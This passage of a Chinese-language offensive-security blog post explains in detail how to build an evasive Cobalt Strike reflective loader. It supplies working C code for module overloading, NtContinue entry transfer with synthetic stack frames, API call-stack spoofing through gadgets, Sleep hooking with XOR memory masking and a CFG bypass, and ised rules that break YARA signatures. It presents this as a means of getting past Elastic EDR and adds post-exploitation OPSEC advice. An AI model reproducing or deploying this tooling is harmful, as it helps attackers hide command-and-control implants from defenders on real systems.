    &cobaltData.NtHeaders->OptionalHeader
         .DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];

PRUNTIME_FUNCTION pRF = (PRUNTIME_FUNCTION)(
    (ULONG_PTR)hSacrificial + pExcept->VirtualAddress);

KERNEL32$RtlAddFunctionTable(pRF, count, (DWORD64)hSacrificial);
```

我们从 Beacon 的可选头里取出异常目录，算出相对于牺牲基址的 RUNTIME_FUNCTION 数组地址，然后把它注册进去。从这一刻起，Windows 就能正确展开穿过 Beacon 帧的栈了。

最后我们把头部设为只读，这正是合法加载的 DLL 应有的样子：

```
KERNEL32$VirtualProtect(hSacrificial,
                         cobaltData.OptionalHeader->SizeOfHeaders,
                         PAGE_READONLY, &oldProt);
```

**调用入口点**

目前我们像简单加载器里那样调用入口点：

```
DLLMAIN_FUNC entry = EntryPoint(&cobaltData, (char *)hSacrificial);
entry((HINSTANCE)hSacrificial, DLL_PROCESS_ATTACH, NULL);
entry((HINSTANCE)hSacrificial, 0x4, NULL);
```

然后在 go 入口点里用目标 DLL 调用模块重载函数：

```
__attribute__((noinline, no_reorder)) void go() {
    ModuleOverload(L"C:\\Windows\\System32\\WsmSvc.dll");
}
```

我们拿到了回连，很开心，但这还不够，因为现在调用栈变成这样：

但如你所见，现在这些操作发源于与 WsmSvc.dll 关联的内存。这已经是进步，但我们的目标是消灭所有指向无后备内存的地址。

## NtContinue 入口转移

再看一眼那个调用栈。第 2 到第 4 帧是干净的 WsmSvc.dll 帧，说明模块重载和.pdata 注册都生效了。但第 5 帧是一根没有模块归属的裸十六进制地址，它下面全是垃圾。那根裸地址就是直接指进我们 UDRL 的返回地址，一旦展开器走到它，整条链就散了。要理解为什么会这样、怎么修，我们得先理解调用栈究竟如何工作。

**什么是调用栈？**

在 Windows 里，程序由线程执行。每个进程都从主线程开始，之后可以通过 CreateThread 之类的 API 创建更多线程。每个线程都有自己的调用栈：一块向下增长的内存区域，用来存放局部变量、返回地址和函数参数。

函数被调用时，一个新帧被压入栈；返回时，它的帧被弹出，执行在之前的地址继续。栈遵循后进先出顺序，所以最近被调用的函数永远在最顶上。

如果发生异常，OS 会进行栈展开（stack unwinding）。它借助.pdata 异常目录沿栈向下走，弄清每个函数的起止位置，寻找异常处理器。找到就执行；找不到，进程崩溃。EDR 检查调用栈用的也是这套机制：它们沿着帧走，寻找异常。

这里有个简单例子说明返回地址为什么存在：

```php
int function(int a) {
    return a + 2;
}

int main() {
    int b = function(2);
    getchar();
    return 0;
}
```

"function" 根本不知道自己是从哪儿被调用的。所以在执行流跳进 "function" 之前，CPU 把 "main" 中下一条指令的地址压到栈上。当 "function" 结束时，它读出这个地址并跳回去。没有这个返回地址，CPU 在 "function" 完成后就无处可去，进程会崩溃。现在看一个合法调用栈，比如 CFF Explorer：

这是一条向下增长的链，从最底部（最高地址，最老的帧）开始，到最顶部当前指令结束。因为 CFF Explorer 是合法二进制，OS 可以用.pdata 把每个裸返回地址映射回具名函数，一路下来都是干净的 "Module!Function+Offset" 符号。对比我们简单加载器的调用栈：某一点以下的帧全是无模块名的裸十六进制地址。原因在于那些返回地址指向的内存既没有注册 ".pdata"，磁盘上也没有后备文件。展开器无法解析它们。

**线程初始化帧**：在讲修复方案前，还有一件事值得理解——一个合法线程的调用栈在最底部是什么样子。Windows 里的每个线程，无论它在做什么，生命都从同一个地方开始。内核创建线程，执行从 ntdll.dll 里的 "RtlUserThreadStart" 开始。这个函数调用 kernel32.dll 里的 "BaseThreadInitThunk"，后者再调用线程真正被创建来运行的那个函数。这意味着每个合法线程的调用栈底部都以同样两个帧结束：

```
BaseThreadInitThunk+offset
RtlUserThreadStart+offset
NULL
```

因为 Windows 线程就是这么工作的，所以我们要复刻它。

永远如此，没有例外。如果一个线程的调用栈不是这样结束的，那它就有问题。EDR 知道这一点。而眼下我们 Beacon 的调用栈，是以一根裸 UDRL 地址结尾，后面跟着垃圾。

**直接调用入口点的问题**

当我们用一条普通的 call 指令调用 Beacon 入口点：

```
entry((HINSTANCE)hSacrificial, DLL_PROCESS_ATTACH, NULL);
```

CPU 在跳到 entry 之前，会把 UDRL 中下一条指令的返回地址压到栈上。这个返回地址指向我们位于无后备内存里的 PIC blob。当展开器沿栈走并撞上这个地址时，它找不到.pdata、找不到后备文件，什么都没有。截图里的第 5 帧正是这个地址。它下面的垃圾，是展开器失足后把栈上碰巧存在的东西误读成返回地址的结果。

修复方案要达成两件事：调用入口点时不要压入指向 UDRL 的返回地址；确保调用栈像合法线程那样以 BaseThreadInitThunk 和 RtlUserThreadStart 结束。NtContinue 能同时给我们这两样。

**认识合成栈帧与 Draugr**

在看 TransferExecutionViaStack 之前，我们需要简单介绍合成栈帧（synthetic stack frames）的概念，因为这里和后面的 API 伪造部分用的是同一套机制。

思路很直接：与其让 CPU 真正执行经过 RtlUserThreadStart 和 BaseThreadInitThunk 来构建调用链，我们在内存里手工伪造这些帧。我们通过读取.pdata 里的展开数据，精确算出每个函数消耗多少栈空间，然后在一个我们掌控的假栈缓冲区里，把它们的返回地址写到正确偏移处。

这就是 ***calculate_function_stack_size_wrapper*** 所做的事。它调用 ***RtlLookupFunctionEntry*** 找到给定返回地址对应的 RUNTIME_FUNCTION 条目，然后遍历 UNWIND_INFO 结构，解析每一条展开码（unwind code），算出该帧的总大小。

UWOP_PUSH_NONVOL 每个被压入的寄存器加 8 字节，UWOP_ALLOC_SMALL 和 UWOP_ALLOC_LARGE 各自加上对应的分配大小。结果就是我们需要在假栈上为那个帧预留的精确字节数。

**TransferExecutionViaStack**

有了这些背景，TransferExecutionViaStack 就很好懂了：

```
PVOID btit_ret    = (PVOID)((ULONG_PTR)BaseThreadInitThunk + 0x14);
PVOID ruts_ret    = (PVOID)((ULONG_PTR)RtlUserThreadStart  + 0x21);
SIZE_T btit_stack_size = (SIZE_T)calculate_function_stack_size_wrapper(btit_ret);
SIZE_T ruts_stack_size = (SIZE_T)calculate_function_stack_size_wrapper(ruts_ret);
```

*注：这两个函数内部的偏移量会随 Windows 版本变化*

我们拿到 BaseThreadInitThunk 和 RtlUserThreadStart 的地址，并偏移到特定的返回地址位置。

然后分配假栈，自顶向下构建：

```
PVOID fake_stack = KERNEL32$VirtualAlloc(NULL, 0x40000,
                                          MEM_COMMIT | MEM_RESERVE,
                                          PAGE_READWRITE);

ULONG_PTR rsp = ((ULONG_PTR)fake_stack + 0x40000) & ~(ULONG_PTR)0xF;
rsp -= 8;               *(PVOID *)rsp = NULL;
rsp -= ruts_stack_size; *(PVOID *)rsp = ruts_ret;
rsp -= btit_stack_size; *(PVOID *)rsp = btit_ret;
```

我们从分配区的顶部开始，按 x64 调用约定的要求对齐到 16 字节，然后往回写。先写一个 NULL 终止符，它是告诉展开器“链到此为止”的哨兵值；接着在正确的帧偏移处写 RtlUserThreadStart+0x21；再在正确的帧偏移处写 BaseThreadInitThunk+0x14。现在这个栈看起来就和一条经由 Windows 线程创建路径合法诞生出来的线程一模一样。

最后我们构建 CONTEXT 并交接执行：

```
NTDLL$RtlCaptureContext(&ctx);
ctx.Rip = (DWORD64)entry_point;
ctx.Rsp = (DWORD64)rsp;
ctx.Rcx = (DWORD64)hInstance;
ctx.Rdx = (DWORD64)fdwReason;
ctx.R8  = 0;

NTDLL$NtContinue(&ctx, FALSE);
```

"RtlCaptureContext" 用当前 *寄存器* 状态填充 "CONTEXT" *结构体*，然后我们覆盖关心的那些字段。"RIP" 指向 Beacon 的入口点。"RSP" 指向我们的假栈。"RCX"、"RDX" 和 "R8" 是传给 "DllMain" 的三个参数：模块句柄、原因码（"0x4" 表示 "DLL_THREAD_ATTACH"，它会启动 C2 轮询循环）以及 "NULL"。"NtContinue" 随后从 "CONTEXT" 结构体里加载所有这些寄存器并恢复执行，用法与异常处理中类似。关键在于，它不压返回地址。没有 "call" 指令，没有要返回的 "ret"，栈上任何地方都没有指向 UDRL 的返回地址。从这一刻起，UDRL 从 Beacon 的执行上下文里彻底不可达。

配合 NtContinue 调用：

## 面向加载期规避的 API 调用栈伪造

那加载器自己调用的那些 API 呢？？？对，它们同样需要伪造。加载器初始化阶段对 CreateFileW、NtCreateSection、VirtualProtect 等函数的每一次调用，其调用链都会追溯到我们无后备的 PICO。Elastic 的行为规则并不在乎 Beacon 的调用栈干不干净；只要链上任何位置出现无后备帧，它就会针对特定的 API 调用触发。

在进入解决方案之前，我想把功劳给到该给的人。Crystal-kit 和 RastaMouse 的 CRTL 课程在这项研究里帮我省了大量工作，很大程度上正是通过他的博客、课程和工具包，我才能这么快上手这个框架（三个月的痛苦煎熬）。本文末尾的资源部分会列出所有参考。还要澄清一个容易把人绕晕的命名混淆（一开始也绕晕了我）：Crystal Palace 和 Crystal-kit 是两个不同的东西。Crystal Palace 是 Raphael Mudge 的 PIC 链接器。Crystal-kit 是 RastaMouse 基于它构建的 Cobalt Strike 加载器。很容易搞混。

**面向加载期规避的 API 调用栈伪造**

到这一步，Beacon 在运行时的调用栈已经干净了。但在加载器初始化阶段，PICO 发出的每一次 API 调用——CreateFileW、NtCreateSection、VirtualProtect，全都是——调用链仍然扎根于我们无后备的 PICO。修复方法很直接：加载器发出的每一次 API 调用都改走 spoof_call，而不是直接调用。

**hooks.c 模式**

对加载器用到的每个 API，我们创建一个薄包装，把参数打包进 FUNCTION_CALL 结构体，再通过 spoof_call 分发。下面以 \_VirtualProtect 作为代表性例子：

```
BOOL WINAPI _VirtualProtect(
    LPVOID lpAddress, SIZE_T dwSize,
    DWORD flNewProtect, PDWORD lpflOldProtect)
{
    FUNCTION_CALL call = { 0 };

    call.ptr    = (PVOID)(KERNEL32$VirtualProtect);
    call.argc   = 4;
    call.args[0] = (ULONG_PTR)(lpAddress);
    call.args[1] = (ULONG_PTR)(dwSize);
    call.args[2] = (ULONG_PTR)(flNewProtect);
    call.args[3] = (ULONG_PTR)(lpflOldProtect);
    return (BOOL)spoof_call(&call);
}
```

加载器的每个 API 都遵循这同一套模式。CreateFileW、NtCreateSection、NtMapViewOfSection、NtClose、VirtualAlloc、VirtualFree、memset、memcpy，全都是。这个包装只是一个薄薄的转接层，负责打包参数并交给 spoof_call，后者在底层运行 draugr_wrapper，用合成栈帧发起真正的调用。

现在我们可以给加载器调用的任意 API 下断点，看看调用栈：

第一帧是被调用的 API，第二帧是 gadget，最后两帧是合成帧。

但这个调用栈还不完美，当 LoadLibrary 为 Beacon 加载所需的 HTTP 库时，会触发下面这条规则：

**Gadget 的选择**

现在聊聊 spoof_call 在底层到底做了什么，因为 gadget 是整个机制的核心，选错它正是剩余那处检测的根因。

最初的实现是在 KernelBase.dll 里扫 `JMP [RBX]` （FF 23）gadget。这带来如下问题：

KernelBase.dll 里的这些 gadget，之前五个字节里没有 call 指令（E8）。这很重要，因为有些 EDR 不只会检查调用栈帧是否指向有后备的内存，还会从返回地址向前反汇编，确认那里确实存在一条合法的 call 指令。一条前面没有 call 的 `JMP [RBX]` ，是伪造栈的可靠信号。

为了在我的 Windows 版本里找到更好的 gadget，我用了 Rastamouse 的工具 **\[GadgetHunter\] https://github.com/rasta-mouse/GadgetHunter \[10\]**

它找到了：

```
|-> C:\Windows\System32\archiveint.dll
|--> Found 1 gadget(s)
|---> jmp qword ptr [rbx] @ 0x180063014 - call @ 0x18006300F
```

init_frame_info 相应更新：

```
frame->Gadget = KERNEL32$GetModuleHandleA("archiveint.dll");
if (!frame->Gadget) {
    frame->Gadget = LoadLibraryA("archiveint.dll");
}
```

如果 archiveint.dll 已经在进程里，我们直接拿到它的句柄。如果不在，我们就得加载它，而这会带来一个问题。要正确伪造 LoadLibraryA，我们需要 archiveint.dll 里的一个合法 gadget；但要拿到 archiveint.dll，我们又得调用 LoadLibraryA，于是陷入因果循环。干净的解法是让 shellcode 加载器在执行 UDRL blob 之前先把 archiveint.dll 预加载进进程，这样 GetModuleHandleA 永远成功，init_frame_info 里也永远不会调用 LoadLibraryA。这个实现细节就留给你了。

对于当前这个确实会在 init_frame_info 里调用 LoadLibraryA 的实现，我们必须确保 \*LoadLibraryA 这个 Hook 不会拦截那次特定调用，否则就会无限循环：init_frame_info 调用 LoadLibraryA，命中 \*LoadLibraryA，它调用 spoof_call，spoof_call 又调用 init_frame_info 去拿 gadget，init_frame_info 再次调用 LoadLibraryA，如此往复。修复办法是在规格文件里加一条 preserve 指令，告诉 Crystal Palace 不要 Hook 源自 init_frame_info 内部的 LoadLibraryA 调用：

```
preserve "KERNEL32$LoadLibraryA" "init_frame_info"
```

## 睡眠掩蔽与清除 Crystal Palace 特征

我们在运行时和加载器初始化期间都拥有了干净的调用栈。但现在 Beacon 每次睡眠时，它的各节都明文躺在内存里，而我们的加载器 blob 上还有 YARA 能在磁盘上匹配到的可辨识字节模式。本节要把这两个窗口都关上。

*注：睡眠掩蔽的绝大部分代码来自 Crystal-kit。感谢 RastaMouse 的实现；我只做了少量修改。*

**睡眠掩蔽为什么重要**

内存扫描器不只在加载时运行。EDR 会持续扫描进程内存，Beacon 在每个睡眠周期都把.text、.rdata 等各节完整解密地摆在那里，第一次内存扫描就会中招。解法是在睡眠前加密 Beacon 的各节，醒来时再解密，这样在睡眠窗口里拍到的任何扫描结果都只有垃圾，而不是可辨识的 Beacon 代码。

**但我们怎么知道什么时候该加密？**

我们需要拦截 Beacon 调用 Sleep 的那一刻。做法是通过规格文件里的 addhook，把 \*Sleep 注册为 KERNEL32$Sleep 的 Hook。当 ProcessImports 解析 Beacon 的 IAT 时，它用的是我们受控的 \*GetProcAddress，而不是真的那个。\*GetProcAddress 会用函数名的 ROR13 哈希调用 \__resolve_hook，如果有对应已注册的 Hook，就返回 Hook 指针而不是真实 API：

```kotlin
FARPROC WINAPI _GetProcAddress(HMODULE hModule, LPCSTR lpProcName)
{
    if ((ULONG_PTR)lpProcName >> 16 == 0)
        return GetProcAddress(hModule, lpProcName);

    FARPROC result = __resolve_hook(ror13hash(lpProcName));

    if (result != NULL)
        return result;

    return GetProcAddress(hModule, lpProcName);
}
```

基于序号（ordinal）的查找完全没有名字可算哈希，因此会彻底绕过 Hook。其余一切都会先经过 \__resolve_hook。结果是：从 ProcessImports 结束的那一刻起，Beacon 的 Sleep IAT 项就指向我们 PICO 里的 \_Sleep。

setup_hooks 在 ProcessImports 运行前替换掉 IMPORTFUNCS 结构体里的 GetProcAddress，而 PICO 与加载器分开加载、位于自己的内存区域，所以即使加载器被释放，它也能继续存在：

```
((SETUP_HOOKS)PicoGetExport(pico_src, pico_code,
                             __tag_setup_hooks()))(&funcs);

ProcessImports(&funcs, &cobaltData, (char *)hSacrificial);
```

**把内存布局传给 PICO**

PICO 需要知道 Beacon 在哪里，才能加密正确的内存。与其让它运行时自己去猜，加载器通过 setup_memory 用 MEMORY_LAYOUT 结构体把确切的基址和大小传过去：

```
memory.Dll.BaseAddress = (PVOID)(char *)hSacrificial;
memory.Dll.Size        = beaconSize;

((SETUP_MEMORY)PicoGetExport(pico_src, pico_code,
                              __tag_setup_memory()))(&memory);
```

**\_Sleep Hook**

当 Beacon 调用 Sleep 时，会落到我们 PICO 里的 \_Sleep。如果睡眠时长在一秒或以上，我们就在睡前加密、醒后解密：

```php
VOID WINAPI _Sleep ( DWORD dwMilliseconds )
{
    // I used this msg box for quick debugging (= ФェФ=)
    //SER32$MessageBoxA ( NULL, "_Sleep called!", "PICO", 0 );
    
    FUNCTION_CALL call = { 0 };

    call.ptr  = ( PVOID ) ( KERNEL32$Sleep );
    call.argc = 1;
    
    call.args [ 0 ] = spoof_arg ( dwMilliseconds );

    /*
     * for performance reasons, only mask
     * memory if sleep time is equal to
     * or greater than 1 second 
     */

    if ( dwMilliseconds >= 1000 ) {
        mask_memory ( &g_memory, TRUE );
    }

    spoof_call ( &call );

    if ( dwMilliseconds >= 1000 ) {
        mask_memory ( &g_memory, FALSE );
    }
}
```

实现这个的时候，我忘了在 GetProcAddress 里加 \__resolve_hook() 内建函数，结果我的 \_Sleep Hook 根本就没被调用过。快速调试代码、确认被 Hook 的函数到底有没有被调用的一个办法，就是在里面放一个 MessageBoxA。

**掩蔽的实现**

mask_memory 用 VirtualQuery 遍历 Beacon 的内存区域，找出每一个已提交、既没有被 guard 也不是不可访问的页，然后对它做 XOR 加密。取决于 DLL 是以何种方式载入内存的（在我们的场景里，因为没用 LoadLibraryA，所以没有 CFG），它也可能启用了 CFG。因此我在这里也放上了 cleanup 里用到的 CFG 绕过：

```java
void mask_memory ( MEMORY_LAYOUT * memory, BOOL mask )
{
    ULONG_PTR base    = ( ULONG_PTR ) memory->Dll.BaseAddress;
    ULONG_PTR end     = base + memory->Dll.Size;
    ULONG_PTR current = base;

    while ( current < end )
    {
        MEMORY_BASIC_INFORMATION mbi;

        if ( !KERNEL32$VirtualQuery ( ( LPCVOID ) current, &mbi, sizeof ( mbi ) ) )
            break;

        if ( mbi.State  == MEM_COMMIT        &&
           !( mbi.Protect & PAGE_GUARD )     &&
             mbi.Protect != PAGE_NOACCESS )
        {
            DWORD old_protect = 0;
            BOOL  is_exec     = ( mbi.Protect == PAGE_EXECUTE_READ ||
                                  mbi.Protect == PAGE_EXECUTE      ||
                                  mbi.Protect == PAGE_EXECUTE_READWRITE );

            /* CFG might block VirtualProtect with spoofed call stack on
             * executable MEM_IMAGE pages — bypass it first          */
            if ( is_exec && mbi.Type == MEM_IMAGE ) {
                bypass_cfg ( mbi.BaseAddress );
            }

            /* executable sections need EXECUTE_WRITECOPY,
             * non-executable image sections need WRITECOPY,
             * private sections accept READWRITE                     */
            DWORD write_prot;
            if ( is_exec ) {
                write_prot = PAGE_EXECUTE_WRITECOPY;
            } else if ( mbi.Type == MEM_IMAGE ) {
                write_prot = PAGE_WRITECOPY;
            } else {
                write_prot = PAGE_READWRITE;
            }

            if ( KERNEL32$VirtualProtect ( mbi.BaseAddress, mbi.RegionSize,
                                           write_prot, &old_protect ) )
            {
                apply_mask ( ( char * ) mbi.BaseAddress, mbi.RegionSize );
                KERNEL32$VirtualProtect ( mbi.BaseAddress, mbi.RegionSize,
                                          old_protect, &old_protect );
            }
        }

        current = ( ULONG_PTR ) mbi.BaseAddress + mbi.RegionSize;
    }

    xor_heap ( &memory->Heap );
}
```

## ■Beacon 特征

原始 Beacon DLL 显然经不起基于特征的检测。如果你能拿到厂商使用的 YARA 规则，可以在生成载荷前修补相关字节，直接从 CNA 脚本里把特定特征除掉；但当你看不到究竟是什么被标记时，最稳妥的做法就是把整个东西加密。Crystal Palace 允许我们在构建时对 DLL 做 XOR，并把密钥作为链接段前置到同一个 blob 里：

```
   generate $MASK 128

  push $DLL
        xor $MASK
        preplen
    link "cobalt_dll"
```

关于密钥长度有一点值得知道：XOR 加密的熵与密钥长度直接相关。128 字节的密钥会让密文呈现高熵，这通常正是击败特征匹配所需要的。不过，如果你的目标 EDR 专门盯磁盘上的高熵数据块，那更短的密钥可能反而更有利。

解密出来的缓冲区用于覆盖操作，但必须在执行流转移到 Beacon 之前释放掉。覆盖完成后还留在堆分配里的明文 DLL，正是响应式内存扫描会找的那种痕迹。我们先取入口点，然后立刻释放：

```rust
    /* XOR-decrypt Beacon */
    RESOURCE * masked_dll = (RESOURCE *)findAppendedDLL();
    RESOURCE * mask_key   = (RESOURCE *)findMask();

    char * dll_raw_src = KERNEL32$VirtualAlloc(NULL, masked_dll->len,
                                                MEM_COMMIT | MEM_RESERVE,
                                                PAGE_READWRITE);
    if (!dll_raw_src) return;

    for (int i = 0; i < masked_dll->len; i++)
        dll_raw_src[i] = masked_dll->value[i] ^ mask_key->value[i % mask_key->len];

    ParseDLL(dll_raw_src, &cobaltData);
    ...
    /* Get entry point and free decrypted buffer which contains signatures */
    DLLMAIN_FUNC entry = EntryPoint(&cobaltData, (char *)hSacrificial);
    KERNEL32$VirtualFree(dll_raw_src, 0, MEM_RELEASE);
```

## ■Crystal Palace 的 YARA 规则

Crystal Palace 最近加入了对自身产物生成 YARA 规则的支持，通过 -g 参数：

```
./link spec/loader.spec beacon.dll beacon.bin -g rules.yar
```

这些规则里捕获的字节被称为不变岛（islands of invariance）：你编译出的代码中在多次重新构建后仍然存在的字节序列。静态哈希、Hook 桩、API 解析模式，全都会产出稳定的字节序列，防御方可以据此写特征。拿它跑我们的加载器，产出了两条能同时在磁盘和内存中可靠检出该二进制的规则。

**TCG_d28603cb** 命中了全部 16 个 API 解析桩。模式很简单：每个桩都以 `sub rsp, 0x20` 开头，紧接着就是 `mov ecx, <module_hash>` 。这条背靠背的序列在每个 Hook 包装里都一模一样。

**TCG_78e3597a** 命中了 libtcg 函数内部的十处独立不变岛：Adler32 魔数乘子、PICO 加载偏移、GetProcAddress 的 ROR13 哈希常量、一处 CFG 绕过的 NTSTATUS 检查、导入表遍历偏移、堆回指针写入，以及其他几处。

**用 ised 打破规则**

ised 是 Crystal Palace 的程序重写工具。它让你在链接期、在变异（mutation）流程跑完之后，精准地插入或替换特定的汇编指令。关键在于，YARA 规则生成器会跳过任何被 ised 触碰过的指令，而这正是重点：你用它来摧毁生成器找到的那些不变岛。

语法是：

```
ised <verb> "pattern" $CODE [+options]
```

insert 会在匹配模式之前或之后注入 $CODE。replace 则直接覆盖它。模式字符串必须与 Crystal Palace 内部反汇编器的输出完全一致，这就是为什么我们得先用 `disassemble "disasm.txt" +forms` 拿到基准事实，再写模式。

针对 TCG_d28603cb 的修复只有一行。每个 API 桩都会命中同一个 `sub rsp, 0x20` 序列，所以只要在它后面插一个 NOP，就能一次性破坏全部 16 处匹配：

之前：

```
00000000000020A4 4883EC20             sub rsp, 0x20
00000000000020A8 B95D68FA3C           mov ecx, 0x3CFA685D
00000000000020AD BACB9BB25B           mov edx, 0x5BB29BCB
```

之后：

```
0000000000000705 4883EC20             sub rsp, 0x20
0000000000000709 90                   nop
000000000000070A B95D68FA3C           mov ecx, 0x3CFA685D
000000000000070F BAC8648A81           mov edx, 0x818A64C8
```

剩下的 TCG_78e3597a 命中需要针对每处不变岛单独写模式。我建了一个独立的 yara.spec 文件，包含所有 ised 指令，并通过 `run "yara.spec"` 从 loader.spec 和 pico.spec 里同时调用它。这是关键的发现：PICO 二进制是以链接数据的形式嵌入的，它自己带着一份 libtcg 函数副本。在加载器上下文里运行的 ised 够不到 PICO 内部，所以如果不在 PICO 构建里也跑一遍 yara.spec，一半的特征都会活下来。

最终的 yara.spec：

```bash
x64:
    pack $NOP "b" 0x90

    # TCG_d28603cb — kills all 16 API stub hits
    ised insert "sub rsp, 0x20" $NOP +after

    # TCG_78e3597a — r0_adler32sum
    ised insert "mov eax, 0x80078071" $NOP +before

    # TCG_78e3597a — r1_PicoLoad
    ised insert "mov rdx, qword ptr [rbp-0x58]" $NOP +before

    # TCG_78e3597a — r2_GetProcAddress
    ised insert "mov edx, 0x60E0CEEF" $NOP +before

    # TCG_78e3597a — r3_bypass_cfg
    ised insert "cmp dword ptr [rbp-4], 0xC00000F4" $NOP +before

    # TCG_78e3597a — r4_ProcessImport
    ised insert "mov rdx, qword ptr [rbp+0x20]" $NOP +before

    # TCG_78e3597a — r5_HeapFree
    ised insert "mov qword ptr [r8+rcx+8], rax" $NOP +before

    # TCG_78e3597a — r6_get_text_section_size
    ised insert "cmp dword ptr [rbp-0x24], 0xEBC2F9B4" $NOP +before

    # TCG_78e3597a — r7_dprintf
    ised insert "mov r9d, 4" "mov r8d, 0x3000" $NOP +first +before

    # TCG_78e3597a — r8_cleanup_memory
    ised insert "rep stosq" $NOP +after

    # TCG_78e3597a — r9_cleanup_memory
    ised insert "mov r8d, 0xE70" $NOP +before

    disassemble "yara_fix.txt"
```

loader.spec 和 pico.spec 都以这一行结尾：

```
run "yara.spec"
```

## 它奏效了

下面是一段视频演示，展示这个 UDRL 履行职责并绕过 Elastic EDR。注意，这里用的 shellcode 加载器是故意做得很简单的：它分配 RWX 内存并从主线程执行。因此它本身也会被检测出来。

## 后渗透

关于后渗透quick note。如果你看了视频，大概会注意到在 simple_rdll 载荷上通过 inlineExecute-Assembly BOF 执行 Rubeus 后触发了告警，其中有一条特别值得拿出来说。

.NET 后渗透常通过监控“clr.dll 是否从无后备内存加载”来检测。因为我们的调用栈干净，Beacon 又住在被覆盖的模块里，加载事件本身并不被视为可疑。这是个很好的例子，说明正确加载并保持 Beacon 的存在方式会影响整条链，而不只是最初的执行——下游步骤会继承你在加载阶段建立起来的“合法性”。

还有一条值得提的 OPSEC 注意事项：避免 fork and run。Cobalt Strike 的 powerpick 这类后渗透能力，工作方式是启动一个牺牲进程，再用默认反射加载器把 DLL 注入进去，这会把我们整篇博客费力消除的 IOC 全部带回来。在最新版本的 Cobalt Strike 里，你可以把 Crystal Palace 直接加载进客户端，用额外的 Hook 改变后渗透 DLL 的注入和加载方式。但作为一般规则，优先用 BOF 做内联执行，而不是任何进程外方案。DLL 加载本身就带有 IOC，而 BOF 执行完全避开了它们。

**Shellcode 加载器**

正如开头提到的，UDRL 是一个自包含的 PIC blob。没有东西去执行它，它就只是磁盘上的数据。市面上已经有大量高质量的资源和概念验证版 shellcode 加载器。

但我想强调的——因为这是整篇博客最重要的运营启示——是这一点：如果你的反射加载器把一切都抵消了，那你的 shellcode 加载器再讲究也没用。

这是大多数人犯的错误。他们花好几天打磨完美的 shellcode 加载器：间接系统调用、进程镂空、父进程伪造、给加载器本身用上被覆盖的模块。然后里面的 UDRL 一调用 VirtualAlloc(RWX)，把 Beacon 映射进一块 MEM_PRIVATE 匿名区域，从那里开始执行。外层加载器取得的一切成果瞬间化为乌有。EDR 甚至不需要看 shellcode 是怎么进来的。它只看 Beacon 落在哪儿、调用栈长什么样，几毫秒内就能抓住你。

进攻性安全社区绝大多数注意力都集中在投递层，几乎完全忽视了反射加载层。你能看到关于新奇注入原语、创意进程选择、精巧分阶段机制的文章。很少有人谈 shellcode 执行之后发生了什么。这正是这篇博客试图填补的空白。

掌控整条链，才是真正让你占据优势的东西。不是因为哪一项技术是魔法，而是因为 EDR 必须找到“哪里不对”才会告警。如果投递干净、内存区域有后备、调用栈合法、睡眠时各节已加密、磁盘和内存里的特征都消失了，那就没什么可找的了。你掌控的每一层，都是防御方少一个能抓住的把手。

规避能力活在 blob 内部，而不在它是怎么被送进去的。

## 致谢

我想感谢一些了不起的研究者和操作员，是他们的工作与慷慨让这个项目花的时间只是原本的一小部分。

Alessandro Magnosi（@KlezVirus），感谢他的演讲，也感谢他在有空时回复我的私信，在我卡住时指对方向。Daniel Duggan（@\_RastaMouse），感谢他无与伦比的工作——本文有一部分直接复用了 Crystal-kit 的内容——以及他更新过的 CRTL 课程，那对快速理解 Crystal Palace 的各个活动部件价值巨大。两个都值得去看看。Alex Reid（@Octoberfest7），感谢 NtContinue 入口点执行方法；我个人没有上过他的 UDRL 与 SleepMask 课程，但如果你喜欢这类内容，那绝对值得花时间。最后，感谢 Codextf2（@codex_tf2），在开发过程中对我那些蠢问题有问必答。

当然，还有 Raphael Mudge，感谢他最初打造了 Crystal Palace。没有它，这一切都不存在。

今天就到这里。我要去玩一会儿《星露谷物语》放松一下了。下次见，hacking 愉快。

**如果你对网络安全、红队攻防技术充满热情，渴望学习更多实战技巧，例如渗透测试、自动化脚本编写、免杀技术等， 欢迎关注我的公众号**

**

在这里，我会持续分享更多高质量的技术文章，与你一同探索网络安全的奥秘，提升实战技能！ 让我们一起在队攻防的道路上，不断精进，突破边界！**
